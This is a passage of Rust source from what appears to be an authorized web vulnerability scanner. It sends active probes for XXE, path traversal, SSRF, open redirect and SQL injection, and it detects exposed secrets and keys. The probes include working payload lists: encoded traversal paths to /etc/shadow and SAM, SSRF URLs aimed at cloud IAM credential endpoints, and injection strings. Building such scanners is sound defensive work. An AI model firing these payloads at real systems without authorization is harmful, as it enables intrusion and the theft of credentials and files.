        (soap_payload, "application/soap+xml"),
    ];

    'outer: for target in &targets {
        for (payload, content_type) in probes {
            let Ok(resp) = client
                .post(target.clone())
                .header("Content-Type", *content_type)
                .body(*payload)
                .send()
                .await
            else {
                continue;
            };

            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let body = String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]);
            let body_lower = body.to_lowercase();

            // High confidence: file content visible in response
            for sig in unix_sigs {
                if body.contains(sig) {
                    let idx = body.find(sig).unwrap_or(0);
                    let start = idx.saturating_sub(20);
                    let end = (idx + 120).min(body.len());
                    findings.push(finding(
                        rule,
                        target,
                        Some("file:///etc/passwd".into()),
                        "active probe",
                        format!(
                            "XXE confirmed: /etc/passwd content leaked, found '{sig}': ...{}...",
                            sample(&body[start..end], 180)
                        ),
                    ));
                    break 'outer;
                }
            }
            for sig in win_sigs {
                if body_lower.contains(sig) {
                    let idx = body_lower.find(sig).unwrap_or(0);
                    let start = idx.saturating_sub(20);
                    let end = (idx + 120).min(body.len());
                    findings.push(finding(
                        rule,
                        target,
                        Some("file:///c:/windows/win.ini".into()),
                        "active probe",
                        format!(
                            "XXE confirmed (Windows): win.ini leaked, found '{sig}': ...{}...",
                            sample(&body[start..end], 180)
                        ),
                    ));
                    break 'outer;
                }
            }

            // Medium confidence: parser error proves entity processing is enabled
            for sig in dtd_error_sigs {
                if body_lower.contains(sig) {
                    findings.push(finding(
                        rule, target, Some("DTD processing detected".into()), "active probe",
                        format!(
                            "XXE (error-based): XML parser processes external entities — '{sig}' in response. \
Blind XXE via out-of-band channel likely exploitable."
                        ),
                    ));
                    break 'outer;
                }
            }
        }
    }

    findings
}

// ── Path Traversal / LFI ─────────────────────────────────────────────────────

async fn check_path_traversal(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // (payload, "unix"|"win"|"php"|"any")
    let payloads: &[(&str, &str)] = &[
        // ── Unix basic ────────────────────────────────────────────────
        ("../etc/passwd", "unix"),
        ("../../etc/passwd", "unix"),
        ("../../../etc/passwd", "unix"),
        ("../../../../etc/passwd", "unix"),
        ("../../../../../etc/passwd", "unix"),
        ("/etc/passwd", "unix"),
        // ── Single URL-encoding (%2F) ─────────────────────────────────
        ("..%2F..%2F..%2F..%2Fetc%2Fpasswd", "unix"),
        ("%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", "unix"),
        ("%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd", "unix"),
        // ── Double URL-encoding (%252F) ───────────────────────────────
        ("..%252F..%252F..%252F..%252Fetc%252Fpasswd", "unix"),
        (
            "%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd",
            "unix",
        ),
        // ── Overlong / Unicode slash bypasses ────────────────────────
        ("..%c0%af..%c0%af..%c0%af..%c0%afetc%c0%afpasswd", "unix"),
        (
            "..%ef%bc%8f..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd",
            "unix",
        ),
        // ── Path obfuscation ─────────────────────────────────────────
        ("....//....//....//....//etc//passwd", "unix"),
        ("..././..././..././..././etc/passwd", "unix"),
        ("....\\//....\\//....\\//etc//passwd", "unix"),
        (".%2e/.%2e/.%2e/.%2e/etc/passwd", "unix"),
        ("%2e./%2e./%2e./%2e./etc/passwd", "unix"),
        // ── Null-byte truncation (extension bypass) ───────────────────
        ("../../../../etc/passwd%00", "unix"),
        ("../../../../etc/passwd%00.jpg", "unix"),
        ("../../../../etc/passwd\0.png", "unix"),
        // ── Linux sensitive files ─────────────────────────────────────
        ("../../../../etc/shadow", "unix"),
        ("../../../../etc/hosts", "unix"),
        ("../../../../etc/issue", "unix"),
        ("../../../../proc/self/environ", "unix"),
        ("../../../../proc/self/cmdline", "unix"),
        ("../../../../proc/version", "unix"),
        ("../../../../proc/net/tcp", "unix"),
        // ── PHP stream wrappers ───────────────────────────────────────
        (
            "php://filter/convert.base64-encode/resource=/etc/passwd",
            "php",
        ),
        (
            "php://filter/read=convert.base64-encode/resource=/etc/passwd",
            "php",
        ),
        (
            "php://filter/convert.base64-encode/resource=../../config.php",
            "php",
        ),
        ("expect://id", "php"),
        // ── Windows basic ─────────────────────────────────────────────
        ("../../../../windows/win.ini", "win"),
        ("..\\..\\..\\..\\windows\\win.ini", "win"),
        ("..%5C..%5C..%5C..%5Cwindows%5Cwin.ini", "win"),
        // ── Windows double-encoding ───────────────────────────────────
        ("..%255C..%255C..%255C..%255Cwindows%255Cwin.ini", "win"),
        // ── Windows overlong backslash ────────────────────────────────
        ("..%c0%5c..%c0%5c..%c0%5cwindows%c0%5cwin.ini", "win"),
        // ── Windows absolute paths ────────────────────────────────────
        ("C:\\windows\\win.ini", "win"),
        ("C:/windows/win.ini", "win"),
        ("C:\\boot.ini", "win"),
        ("..\\..\\..\\..\\boot.ini", "win"),
        // ── Windows system files ──────────────────────────────────────
        ("../../../../windows/system32/drivers/etc/hosts", "win"),
        ("../../../../windows/system32/config/SAM", "win"),
    ];

    let unix_sigs: &[(&str, &str)] = &[
        ("root:x:0:0:", "unix-passwd"),
        ("root:0:0:", "unix-passwd"),
        ("/bin/bash", "unix-passwd"),
        ("/bin/sh", "unix-passwd"),
        ("nobody:x:", "unix-passwd"),
        ("daemon:x:", "unix-passwd"),
        ("root:$", "unix-shadow"), // /etc/shadow
        ("127.0.0.1\tlocalhost", "unix-hosts"),
        ("DOCUMENT_ROOT=", "environ"),
        ("PWD=/", "environ"),
        ("PATH=/", "environ"),
        ("Linux version ", "proc-version"),
        ("tcp_wrappers", "proc-net"),
    ];
    let win_sigs: &[(&str, &str)] = &[
        ("[fonts]", "win-ini"),
        ("[extensions]", "win-ini"),
        ("[mci extensions]", "win-ini"),
        ("for 16-bit app support", "win-ini"),
        ("[boot loader]", "boot-ini"),
        ("operating systems", "boot-ini"),
    ];
    // PHP base64 filter returns a long base64 blob (>100 chars, only base64 chars)
    let php_b64_re = regex::Regex::new(r"[A-Za-z0-9+/]{60,}={0,2}").expect("regex");

    // File/path-like param names to prioritise
    let file_param_names = [
        "file", "path", "page", "template", "include", "document", "folder", "dir", "load", "read",
        "view", "content", "src", "source", "download", "filename", "filepath", "f", "doc", "name",
        "resource", "module", "cat", "lang", "locale", "layout", "action",
    ];

    let mut cases: Vec<(Url, Vec<(String, String)>, String)> = Vec::new();

    for url in crawled_urls {
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (k, v) in &pairs {
            let k_lower = k.to_lowercase();
            if file_param_names.iter().any(|fp| k_lower.contains(fp))
                || v.contains('/')
                || v.contains('\\')
                || v.ends_with(".php")
                || v.ends_with(".html")
                || v.ends_with(".txt")
                || v.ends_with(".tpl")
            {
                cases.push((url.clone(), pairs.clone(), k.clone()));
            }
        }
    }

    // Fallback: probe common file param names on base URL
    for param in &file_param_names {
        cases.push((base_url.clone(), vec![], (*param).to_string()));
    }
    // Cap at 40 cases to avoid scan timeout
    cases.truncate(40);

    'outer: for (url, orig_pairs, probe_key) in &cases {
        for (payload, kind) in payloads {
            let probe_url = build_probe_url(url, orig_pairs, probe_key, payload);
            let Ok(resp) = client.get(probe_url.clone()).send().await else {
                continue;
            };
            let status = resp.status().as_u16();
            if status == 404 {
                continue;
            }
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let cap = bytes.len().min(max_body_bytes);
            let body = String::from_utf8_lossy(&bytes[..cap]);

            match *kind {
                "unix" | "php" => {
                    for (sig, sig_type) in unix_sigs {
                        if body.contains(sig) {
                            let idx = body.find(sig).unwrap_or(0);
                            let start = idx.saturating_sub(20);
                            let end = (idx + 120).min(body.len());
                            findings.push(finding(
                                rule, &probe_url, Some(probe_key.clone()), "active probe",
                                format!("Path traversal/LFI ({sig_type}) via '{probe_key}={payload}': signature '{sig}' found: ...{}...", sample(&body[start..end], 180)),
                            ));
                            break 'outer;
                        }
                    }
                    // PHP wrapper — long base64 blob in response body
                    if *kind == "php" && status == 200 && php_b64_re.is_match(&body) {
                        findings.push(finding(
                            rule, &probe_url, Some(probe_key.clone()), "active probe",
                            format!("PHP stream wrapper accepted: '{probe_key}={payload}' returned base64-encoded file content (php://filter)"),
                        ));
                        break 'outer;
                    }
                }
                "win" => {
                    let body_lower = body.to_lowercase();
                    for (sig, sig_type) in win_sigs {
                        if body_lower.contains(sig) {
                            let idx = body_lower.find(sig).unwrap_or(0);
                            let start = idx.saturating_sub(20);
                            let end = (idx + 120).min(body.len());
                            findings.push(finding(
                                rule, &probe_url, Some(probe_key.clone()), "active probe",
                                format!("Path traversal/LFI (Windows, {sig_type}) via '{probe_key}={payload}': ...{}...", sample(&body[start..end], 180)),
                            ));
                            break 'outer;
                        }
                    }
                }
                _ => {}
            }
        }
    }

    findings
}

// ── SSRF probe ───────────────────────────────────────────────────────────────

async fn check_ssrf(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // Params commonly used to fetch remote content
    let ssrf_param_names = [
        "url", "uri", "host", "endpoint", "src", "source", "image", "link", "fetch", "request",
        "load", "target", "api", "proxy", "callback", "webhook", "data", "resource", "feed",
        "dest", "path", "to", "redirect", "return", "next", "site", "ref", "href", "action",
        "import", "upload", "download", "remote",
    ];

    // ── SSRF probe table ───────────────────────────────────────────────────────
    // (inject_url, label, response_signatures, case_sensitive)
    // Ordered: highest-impact cloud metadata first, then localhost bypasses, then internal services
    let probes: &[(&str, &str, &[&str], bool)] = &[
        // ── AWS IMDSv1 ────────────────────────────────────────────────────────
        (
            "http://169.254.169.254/latest/meta-data/",
            "AWS IMDSv1 metadata root",
            &[
                "ami-id",
                "instance-id",
                "security-credentials",
                "iam/",
                "local-ipv4",
                "hostname",
            ],
            false,
        ),
        (
            "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "AWS IAM credentials",
            &["AccessKeyId", "SecretAccessKey", "Token", "Expiration"],
            true,
        ),
        (
            "http://169.254.169.254/latest/user-data",
            "AWS user-data",
            &["#!/bin", "cloud-init", "Content-Type: multipart"],
            true,
        ),
        // ── AWS DNS bypass (blocks 169.254.x.x but not DNS) ──────────────────
        (
            "http://169.254.169.254.nip.io/latest/meta-data/",
            "AWS IMDSv1 via nip.io DNS bypass",
            &["ami-id", "instance-id", "iam/"],
            false,
        ),
        // ── GCP metadata ──────────────────────────────────────────────────────
        (
            "http://metadata.google.internal/computeMetadata/v1/",
            "GCP metadata (v1)",
            &["computeMetadata", "project", "instance"],
            true,
        ),
        (
            "http://169.254.169.254/computeMetadata/v1/",
            "GCP metadata via link-local IP",
            &["computeMetadata", "project"],
            true,
        ),
        (
            "http://metadata.google.internal/",
            "GCP metadata root",
            &["computeMetadata"],
            true,
        ),
        // ── Azure IMDS ────────────────────────────────────────────────────────
        (
            "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
            "Azure IMDS",
            &[
                "azEnvironment",
                "location",
                "vmId",
                "subscriptionId",
                "resourceId",
            ],
            true,
        ),
        // ── DigitalOcean ──────────────────────────────────────────────────────
        (
            "http://169.254.169.254/metadata/v1.json",
            "DigitalOcean metadata",
            &["droplet_id", "hostname", "public_keys", "region"],
            true,
        ),
        // ── Alibaba Cloud ─────────────────────────────────────────────────────
        (
            "http://100.100.100.200/latest/meta-data/",
            "Alibaba Cloud metadata",
            &["instance-id", "eipv4", "region-id"],
            false,
        ),
        // ── OpenStack ────────────────────────────────────────────────────────
        (
            "http://169.254.169.254/openstack/",
            "OpenStack metadata",
            &["content_id", "uuid", "availability_zone"],
            false,
        ),
        // ── Localhost — standard ──────────────────────────────────────────────
        (
            "http://127.0.0.1/",
            "localhost (127.0.0.1)",
            &["apache", "nginx", "iis", "tomcat", "x-powered-by"],
            false,
        ),
        (
            "http://localhost/",
            "localhost (hostname)",
            &["apache", "nginx", "iis", "tomcat"],
            false,
        ),
        // ── Localhost — IP representation bypasses ────────────────────────────
        // Bypass WAFs/filters that only block "127.0.0.1" or "localhost"
        (
            "http://127.1/",
            "localhost short-form (127.1)",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://127.0.1/",
            "localhost variant (127.0.1)",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://0/",
            "localhost 0",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://0.0.0.0/",
            "all-interfaces (0.0.0.0)",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://2130706433/",
            "localhost decimal (2130706433)",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://0x7f000001/",
            "localhost hex (0x7f000001)",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://0177.0.0.1/",
            "localhost octal (0177.0.0.1)",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://[::1]/",
            "localhost IPv6 ([::1])",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://[0:0:0:0:0:0:0:1]/",
            "localhost full IPv6",
            &["apache", "nginx", "iis"],
            false,
        ),
        // URL encoding of @-bypass (some parsers treat before @ as credentials)
        (
            "http://127.0.0.1@evil.com/",
            "localhost @-bypass",
            &["apache", "nginx", "iis"],
            false,
        ),
        // ── Internal services — specific signatures ───────────────────────────
        (
            "http://127.0.0.1:8080/",
            "localhost:8080",
            &["apache", "nginx", "tomcat", "jetty", "x-powered-by: spring"],
            false,
        ),
        (
            "http://127.0.0.1:8443/",
            "localhost:8443",
            &["apache", "nginx", "ssl_error", "certificate"],
            false,
        ),
        (
            "http://127.0.0.1:3000/",
            "localhost:3000 (Node/Rails/dev)",
            &["\"ok\"", "\"status\"", "rails", "express", "sinatra"],
            false,
        ),
        (
            "http://127.0.0.1:8000/",
            "localhost:8000 (Django/Flask)",
            &["django", "flask", "werkzeug", "x-powered-by"],
            false,
        ),
        (
            "http://127.0.0.1:9200/",
            "Elasticsearch (9200)",
            &["cluster_name", "elasticsearch", "\"name\"", "version"],
            false,
        ),
        (
            "http://127.0.0.1:9200/_cat/indices",
            "Elasticsearch index list",
            &["green", "yellow", "red", "index", "docs.count"],
            false,
        ),
        (
            "http://127.0.0.1:6379/",
            "Redis (6379)",
            &["-ERR", "+PONG", "redis_version", "WRONGTYPE"],
            true,
        ),
        (
            "http://127.0.0.1:27017/",
            "MongoDB (27017)",
            &["MongoDB", "ismaster", "you need to enable it"],
            true,
        ),
        (
            "http://127.0.0.1:5432/",
            "PostgreSQL (5432)",
            &["PostgreSQL", "pg_hba.conf", "FATAL"],
            true,
        ),
        (
            "http://127.0.0.1:11211/",
            "Memcached (11211)",
            &["VERSION", "STAT pid", "END\r\n"],
            true,
        ),
        (
            "http://127.0.0.1:4444/",
            "common debug port (4444)",
            &["<html", "{\"", "connected"],
            false,
        ),
        // ── Protocol bypasses ─────────────────────────────────────────────────
        // file:// — server fetches local file, response leaks content
        (
            "file:///etc/passwd",
            "file-scheme /etc/passwd",
            &["root:x:0:0:", "/bin/bash", "nobody:x:"],
            false,
        ),
        (
            "file:///etc/hosts",
            "file-scheme /etc/hosts",
            &["127.0.0.1", "localhost"],
            false,
        ),
        (
            "file:///windows/win.ini",
            "file-scheme win.ini",
            &["[fonts]", "[extensions]", "for 16-bit"],
            false,
        ),
        (
            "file://localhost/etc/passwd",
            "file-scheme with localhost",
            &["root:x:0:0:", "/bin/bash"],
            false,
        ),
        // ── Internal network ranges ───────────────────────────────────────────
        (
            "http://192.168.1.1/",
            "gateway 192.168.1.1",
            &["router", "gateway", "admin", "login", "firmware"],
            false,
        ),
        (
            "http://192.168.0.1/",
            "gateway 192.168.0.1",
            &["router", "gateway", "admin", "login", "firmware"],
            false,
        ),
        (
            "http://10.0.0.1/",
            "internal 10.0.0.1",
            &["router", "gateway", "admin", "login"],
            false,
        ),
    ];

    let mut cases: Vec<(Url, Vec<(String, String)>, String)> = Vec::new();

    for url in crawled_urls {
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (k, v) in &pairs {
            let k_lower = k.to_lowercase();
            if ssrf_param_names.iter().any(|p| k_lower.contains(p))
                || v.starts_with("http://")
                || v.starts_with("https://")
                || v.starts_with("ftp://")
            {
                cases.push((url.clone(), pairs.clone(), k.clone()));
            }
        }
    }

    for param in &ssrf_param_names {
        cases.push((base_url.clone(), vec![], (*param).to_string()));
    }

    // Cap cases to avoid long scan times — prefer crawled URL params (they're real)
    let crawled_case_count = cases.iter().filter(|(u, _, _)| *u != *base_url).count();
    if crawled_case_count == 0 {
        cases.truncate(5); // only try top 5 generic params if no real params found
    }

    'outer: for (url, orig_pairs, probe_key) in &cases {
        for (inject_url, probe_name, sigs, case_sensitive) in probes {
            let probe_url = build_probe_url(url, orig_pairs, probe_key, inject_url);
            let Ok(resp) = client.get(probe_url.clone()).send().await else {
                continue;
            };
            let status = resp.status().as_u16();
            // Accept 200, 403, 500 — server may return error but still leak content
            if status == 404 || status == 400 {
                continue;
            }
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let cap = bytes.len().min(max_body_bytes);
            let raw = String::from_utf8_lossy(&bytes[..cap]);
            let body_cmp: std::borrow::Cow<str> = if *case_sensitive {
                std::borrow::Cow::Borrowed(&raw)
            } else {
                std::borrow::Cow::Owned(raw.to_lowercase())
            };

            for sig in *sigs {
                let sig_cmp = if *case_sensitive {
                    sig.to_string()
                } else {
                    sig.to_lowercase()
                };
                if body_cmp.contains(sig_cmp.as_str()) {
                    let idx = body_cmp.find(sig_cmp.as_str()).unwrap_or(0);
                    let start = idx.saturating_sub(30);
                    let end = (idx + 120).min(raw.len());
                    findings.push(finding(
                        rule, &probe_url, Some(probe_key.clone()), "active probe",
                        format!(
                            "SSRF confirmed: '{probe_key}' accepted '{inject_url}' ({probe_name}), response contains '{sig}': ...{}...",
                            sample(&raw[start..end], 200)
                        ),
                    ));
                    break 'outer;
                }
            }
        }
    }

    findings
}

async fn check_open_redirect(
    _client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
) -> Option<ScanFinding> {
    let probe_target = "https://evil.rulescan-probe.invalid/";
    let default_params = vec![
        "next",
        "url",
        "redirect",
        "return",
        "returnTo",
        "goto",
        "dest",
        "destination",
        "redirect_uri",
        "callback",
        "rurl",
        "target",
        "to",
        "link",
        "forward",
        "path",
        "continue",
        "success_url",
        "return_url",
        "redirect_url",
        "back",
    ];
    let redirect_params: Vec<&str> = rule
        .params
        .get("params")
        .and_then(|v| v.as_array())
        .map(|arr| arr.iter().filter_map(|v| v.as_str()).collect())
        .unwrap_or(default_params);

    let no_follow = reqwest::Client::builder()
        .redirect(Policy::none())
        .timeout(Duration::from_secs(10))
        .user_agent("RuleScan/0.1 authorized-security-assessment")
        .build()
        .ok()?;

    // Probe params already found on crawled pages (most likely to be real redirects)
    for url in crawled_urls {
        let orig_pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (probe_key, _) in &orig_pairs {
            if !redirect_params
                .iter()
                .any(|p| p.eq_ignore_ascii_case(probe_key))
            {
                continue;
            }
            let mut probe_url = url.clone();
            {
                let mut qp = probe_url.query_pairs_mut();
                qp.clear();
                for (k, v) in &orig_pairs {
                    qp.append_pair(k, if k == probe_key { probe_target } else { v });
                }
            }
            let Ok(resp) = no_follow.get(probe_url).send().await else {
                continue;
            };
            let status = resp.status().as_u16();
            if (301..=308).contains(&status) {
                if let Some(loc) = header_value(resp.headers(), "location") {
                    if loc.contains("evil.rulescan-probe.invalid") {
                        return Some(finding(
                            rule,
                            url,
                            Some(probe_key.clone()),
                            "active probe",
                            format!("Parameter '{probe_key}' on {url} redirected to: {loc}"),
                        ));
                    }
                }
            }
        }
    }

    // Fallback: inject redirect params into base URL
    for param in &redirect_params {
        let mut probe_url = base_url.clone();
        probe_url.query_pairs_mut().append_pair(param, probe_target);
        let Ok(response) = no_follow.get(probe_url).send().await else {
            continue;
        };
        let status = response.status().as_u16();
        if (301..=308).contains(&status) {
            if let Some(location) = header_value(response.headers(), "location") {
                if location.contains("evil.rulescan-probe.invalid") {
                    return Some(finding(
                        rule,
                        base_url,
                        Some((*param).to_string()),
                        "active probe",
                        format!(
                            "Parameter '{param}' reflected external domain in Location: {location}"
                        ),
                    ));
                }
            }
        }
    }

    None
}

async fn check_sql_error_probe(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // Comprehensive error signatures across all major databases (all lowercase)
    let sql_sigs: &[&str] = &[
        // ── MySQL / MariaDB ──────────────────────────────────────────────────
        "you have an error in your sql syntax",
        "warning: mysql_",
        "warning: mysqli_",
        "mysql_num_rows()",
        "mysql_fetch_array()",
        "mysql_fetch_assoc()",
        "supplied argument is not a valid mysql",
        "column count doesn't match value count",
        "commands out of sync",
        "unknown column",
        // ── PostgreSQL ───────────────────────────────────────────────────────
        "pg::syntaxerror",
        "pg::invalidtextrepresentation",
        "syntax error at or near",
        "unterminated quoted string",
        "invalid input syntax for type",
        "operator does not exist: integer",
        "missing from-clause entry for table",
        "subquery must return only one column",
        // ── MSSQL / Azure SQL ────────────────────────────────────────────────
        "unclosed quotation mark after the character string",
        "quoted string not properly terminated",
        "microsoft ole db provider for sql server",
        "microsoft odbc sql server driver",
        "incorrect syntax near",
        "mssql_query()",
        "sqlsrv_query()",
        "odbc_exec()",
        "syntax error converting",
        "conversion failed when converting",
        "procedure or function",
        "[sql server]",
        "[sqlserver]",
        "sql server error",
        // ── Oracle ───────────────────────────────────────────────────────────
        "ora-00907",
        "ora-00911",
        "ora-01756",
        "ora-00933",
        "ora-01747",
        "ora-00923",
        "ora-00942",
        "ora-06550",
        "ora-00936",
        "sql command not properly ended",
        "missing expression",
        // ── SQLite ───────────────────────────────────────────────────────────
        "sqlite3::exception",
        "sqlite_error",
        "sqlite3.operationalerror",
        "sqlite3.programmingerror",
        "unable to open database file",
        "no such column",
        "no such table",
        // ── DB2 ─────────────────────────────────────────────────────────────
        "db2 sql error",
        "sqlcode=-",
        "cli driver incomplete connection string",
        "com.ibm.db2",
        // ── Sybase ───────────────────────────────────────────────────────────
        "sybase.jdbc",
        "com.sybase.jdbc",
        // ── Informix ─────────────────────────────────────────────────────────
        "com.informix.jdbc",
        "informixerror",
        // ── JDBC / Java ORM (Hibernate, JPA) ─────────────────────────────────
        "java.sql.sqlexception",
        "java.sql.syntax",
        "org.hibernate.exception",
        "org.springframework.jdbc",
        "javax.persistence.persistenceexception",
        "entitymanager",
        "hibernateexception",
        "queryexception",
        // ── PHP / Laravel / Symfony / Eloquent ───────────────────────────────
        "sqlstate[",
        "illuminate\\database",
        "doctrine\\dbal",
        "a database error occurred",
        "invalid sql statement",
        // ── Generic ──────────────────────────────────────────────────────────
        "syntax error in query",
        "error in query expression",
        "nativeerror",
        "bad sql grammar",
        "cannot execute query",
        "unexpected end of command",
    ];

    // Multiple probe payloads — first match wins
    let probes: &[(&str, &str)] = &[
        ("'", "single-quote"),
        ("''", "doubled-quote"),
        ("\\", "backslash"),
        ("1' AND '1'='2", "boolean-string"),
        ("1 AND 1=0", "boolean-numeric"),
        ("1 OR 1=1--", "tautology"),
        ("'; SELECT 1--", "stacked-query"),
        ("1 UNION SELECT NULL--", "union-probe"),
        ("1; WAITFOR DELAY '0:0:0'--", "mssql-timing"),
    ];

    // ── Probe crawled URL params ───────────────────────────────────────────
    'pages: for url in crawled_urls {
        let orig_pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        if orig_pairs.is_empty() {
            continue;
        }

        for (probe_key, _) in &orig_pairs {
            for (payload, payload_name) in probes {
                let mut probe_url = url.clone();
                {
                    let mut qp = probe_url.query_pairs_mut();
                    qp.clear();
                    for (k, v) in &orig_pairs {
                        qp.append_pair(k, if k == probe_key { payload } else { v });
                    }
                }
                let Ok(response) = client.get(probe_url.clone()).send().await else {
                    continue;
                };
                let Ok(bytes) = response.bytes().await else {
                    continue;
                };
                let body = String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)])
                    .to_lowercase();

                for sig in sql_sigs {
                    if body.contains(sig) {
                        let idx = body.find(sig).unwrap_or(0);
                        let start = idx.saturating_sub(30);
                        let end = (idx + 120).min(body.len());
                        findings.push(finding(
                            rule, &probe_url, Some(probe_key.clone()), "active probe",
                            format!("SQL error ({payload_name}): '{sig}' triggered with {probe_key}={payload}: ...{}...", sample(&body[start..end], 160)),
                        ));
                        break 'pages;
                    }
                }
            }
        }
    }

    if !findings.is_empty() {
        return findings;
    }

    // ── Fallback: generic param names on base URL ──────────────────────────
    let generic_params = [
        "id", "search", "q", "query", "user", "name", "page", "item", "cat", "category", "product",
        "article", "post", "tag", "sort", "order", "filter", "type", "lang", "key", "keyword",
    ];
    'fallback: for param in &generic_params {
        for (payload, payload_name) in probes.iter().take(3) {
            // only top 3 for fallback
            let mut probe_url = base_url.clone();
            probe_url.query_pairs_mut().append_pair(param, payload);
            let Ok(response) = client.get(probe_url.clone()).send().await else {
                continue;
            };
            let Ok(bytes) = response.bytes().await else {
                continue;
            };
            let body =
                String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]).to_lowercase();

            for sig in sql_sigs {
                if body.contains(sig) {
                    let idx = body.find(sig).unwrap_or(0);
                    let start = idx.saturating_sub(30);
                    let end = (idx + 120).min(body.len());
                    findings.push(finding(
                        rule,
                        &probe_url,
                        Some(param.to_string()),
                        "active probe",
                        format!(
                            "SQL error ({payload_name}): '{sig}' with {param}={payload}: ...{}...",
                            sample(&body[start..end], 160)
                        ),
                    ));
                    break 'fallback;
                }
            }
        }
    }

    findings
}

fn exposure_signal(path: &str, body: &str, headers: &HeaderMap) -> bool {
    let lower_path = path.to_lowercase();
    let lower_body = body.to_lowercase();
    let content_type = header_value(headers, "content-type")
        .unwrap_or_default()
        .to_lowercase();

    // VCS artifacts
    if lower_path.contains("/.git/") {
        return lower_body.contains("[core]")
            || lower_body.contains("repositoryformatversion")
            || lower_body.starts_with("ref: ");
    }
    if lower_path.contains("/.svn/") {
        return lower_body.contains("svn") || lower_body.contains("<?xml");
    }
    if lower_path.contains("/.hg/") || lower_path.contains("/.bzr/") || lower_path.contains("/cvs/")
    {
        return !body.is_empty();
    }

    // Environment / secrets: require key=value evidence
    if lower_path.ends_with("/.env")
        || lower_path.contains("/.env.")
        || (lower_path.ends_with(".env") && !lower_path.ends_with("noenv"))
    {
        return [
            "app_key=",
            "database_url=",
            "db_password=",
            "db_pass=",
            "aws_secret",
            "secret_key=",
            "password=",
            "token=",
            "api_key=",
            "private_key=",
            "client_secret=",
            "auth_token=",
            "mysql://",
            "postgresql://",
        ]
        .iter()
        .any(|s| lower_body.contains(s));
    }

    // PHP config files
    if lower_path.ends_with("wp-config.php")
        || lower_path.ends_with("config.php")
        || lower_path.ends_with("configuration.php")
        || lower_path.ends_with("settings.php")
    {
        return lower_body.contains("define(")
            || lower_body.contains("db_password")
            || lower_body.contains("$password");
    }

    // YAML / Properties config
    if lower_path.ends_with(".yml")
        || lower_path.ends_with(".yaml")
        || lower_path.ends_with(".properties")
    {
        return lower_body.contains("password")
            || lower_body.contains("secret")
            || lower_body.contains("datasource")
            || lower_body.contains("database");
    }

    // Python settings
    if lower_path.ends_with("settings.py") || lower_path.ends_with("local_settings.py") {
        return lower_body.contains("databases") || lower_body.contains("secret_key");
    }

    // phpinfo and debug pages
    if lower_path.ends_with("phpinfo.php")
        || lower_path.ends_with("info.php")
        || lower_path.ends_with("test.php")
    {
        return lower_body.contains("php version") || lower_body.contains("phpinfo()");
    }

    // SQL dumps
    if lower_path.ends_with(".sql")
        || lower_path.ends_with(".sql.gz")
        || lower_path.ends_with(".dump")
    {
        return lower_body.contains("create table")
            || lower_body.contains("insert into")
            || lower_body.contains("drop table")
            || content_type.contains("text/plain")
            || content_type.contains("application/sql");
    }

    // Archive / backup files — binary signatures
    if lower_path.ends_with(".zip")
        || lower_path.ends_with(".tar")
        || lower_path.ends_with(".tar.gz")
        || lower_path.ends_with(".tgz")
    {
        let is_gzip = bytes_prefix_match(body, &[0x1f, 0x8b]);
        return body.starts_with("PK")
            || is_gzip
            || content_type.contains("zip")
            || content_type.contains("gzip")
            || content_type.contains("x-tar")
            || content_type.contains("octet-stream");
    }

    // Backup source files
    if lower_path.ends_with(".bak")
        || lower_path.ends_with(".old")
        || lower_path.ends_with(".orig")
        || lower_path.ends_with(".backup")
    {
        return lower_body.contains("<?php")
            || lower_body.contains("password")
            || lower_body.contains("database")
            || content_type.contains("text");
    }

    // Log files
    if lower_path.ends_with(".log") || lower_path.contains("/logs/") || lower_path.contains("/log/")
    {
        return body.len() > 50
            && (lower_body.contains("error")
                || lower_body.contains("exception")
                || lower_body.contains("warning")
                || lower_body.contains("[2024")
                || lower_body.contains("[2025")
                || lower_body.contains("[2026"));
    }

    // Private keys and certificates
    if lower_path.ends_with(".key")
        || lower_path.ends_with(".pem")
        || lower_path.ends_with(".ppk")
        || lower_path.ends_with("id_rsa")
        || lower_path.ends_with("id_ecdsa")
        || lower_path.ends_with("id_ed25519")
        || lower_path.ends_with("id_dsa")
    {
        return lower_body.contains("-----begin");
    }

    // Package manifests — any JSON with name+version
    if lower_path.ends_with("package.json") || lower_path.ends_with("composer.json") {
        return lower_body.contains("\"name\"") && lower_body.contains("\"version\"");
    }
    if lower_path.ends_with("yarn.lock")
